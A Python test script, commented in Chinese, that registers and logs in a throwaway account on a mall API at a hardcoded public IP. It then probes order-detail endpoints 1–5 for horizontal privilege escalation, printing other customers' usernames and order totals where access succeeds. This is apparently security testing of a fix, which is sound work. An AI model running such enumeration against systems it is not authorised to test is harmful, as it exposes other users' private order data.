#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
快速测试脚本 - 验证API接口修复
"""

import requests
import json
import random
from datetime import datetime

def test_mall_api():
    base_url = "http://8.155.35.211:8085"
    
    session = requests.Session()
    session.headers.update({
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
        'Accept': 'application/json'
    })
    
    print("Mall API接口测试")
    print("="*50)
    
    # 生成随机用户名
    username = f"testuser_{random.randint(1000, 9999)}"
    password = "test123456"
    telephone = "15175081251"
    
    print(f"测试用户: {username}")
    print(f"测试电话: {telephone}")
    
    try:
        # 1. 获取验证码
        print("\n1. 获取验证码...")
        auth_code_url = f"{base_url}/sso/getAuthCode"
        auth_response = session.get(auth_code_url, params={"telephone": telephone})
        
        print(f"验证码请求: {auth_code_url}?telephone={telephone}")
        print(f"响应状态: {auth_response.status_code}")
        
        auth_code = "123456"  # 默认验证码
        if auth_response.status_code == 200:
            try:
                auth_result = auth_response.json()
                print(f"验证码响应: {auth_result}")
                if auth_result.get('code') == 200:
                    auth_code = auth_result.get('data', '123456')
                    print(f"获取到验证码: {auth_code}")
            except:
                print("验证码响应解析失败，使用默认验证码")
        
        # 2. 注册用户
        print(f"\n2. 注册用户 {username}...")
        register_url = f"{base_url}/sso/register"
        register_data = {
            "username": username,
            "password": password,
            "telephone": telephone,
            "authCode": auth_code
        }
        
        print(f"注册URL: {register_url}")
        print(f"注册数据: {register_data}")
        
        register_response = session.post(register_url, data=register_data)
        print(f"注册响应状态: {register_response.status_code}")
        
        if register_response.status_code == 200:
            try:
                register_result = register_response.json()
                print(f"注册响应: {register_result}")
                if register_result.get('code') == 200:
                    print("✓ 用户注册成功！")
                else:
                    print(f"✗ 注册失败: {register_result.get('message')}")
                    return
            except:
                print("✗ 注册响应解析失败")
                return
        else:
            print(f"✗ 注册请求失败: HTTP {register_response.status_code}")
            try:
                error_info = register_response.json()
                print(f"错误信息: {error_info}")
            except:
                print(f"响应内容: {register_response.text[:200]}")
            return
        
        # 3. 登录用户
        print(f"\n3. 登录用户 {username}...")
        login_url = f"{base_url}/sso/login"
        login_data = {
            "username": username,
            "password": password
        }
        
        print(f"登录URL: {login_url}")
        print(f"登录数据: {login_data}")
        
        login_response = session.post(login_url, data=login_data)
        print(f"登录响应状态: {login_response.status_code}")
        
        token = None
        if login_response.status_code == 200:
            try:
                login_result = login_response.json()
                print(f"登录响应: {login_result}")
                if login_result.get('code') == 200:
                    token = login_result.get('data', {}).get('token')
                    if token:
                        print(f"✓ 登录成功！Token: {token[:30]}...")
                    else:
                        print("✗ 登录成功但未获取到token")
                        return
                else:
                    print(f"✗ 登录失败: {login_result.get('message')}")
                    return
            except:
                print("✗ 登录响应解析失败")
                return
        else:
            print(f"✗ 登录请求失败: HTTP {login_response.status_code}")
            return
        
        # 4. 测试订单详情接口（横向越权测试）
        print(f"\n4. 测试订单详情接口...")
        headers = {'Authorization': f'Bearer {token}'}
        
        # 尝试访问订单ID 1-5
        for order_id in range(1, 6):
            detail_url = f"{base_url}/order/detail/{order_id}"
            detail_response = session.get(detail_url, headers=headers)
            
            print(f"订单{order_id} - 状态: {detail_response.status_code}", end="")
            
            if detail_response.status_code == 200:
                try:
                    detail_result = detail_response.json()
                    if detail_result.get('code') == 200:
                        order_data = detail_result.get('data', {})
                        if order_data:
                            member_username = order_data.get('memberUsername', 'N/A')
                            total_amount = order_data.get('totalAmount', 'N/A')
                            print(f" - ✓ 可访问！用户: {member_username}, 金额: {total_amount}")
                        else:
                            print(" - 空数据")
                    else:
                        print(f" - 访问被拒绝: {detail_result.get('message')}")
                except:
                    print(" - 响应解析失败")
            else:
                print(" - 无法访问")
        
        print(f"\n测试完成！时间: {datetime.now().strftime('%H:%M:%S')}")
        
    except Exception as e:
        print(f"测试过程中发生异常: {str(e)}")

if __name__ == "__main__":
    test_mall_api()
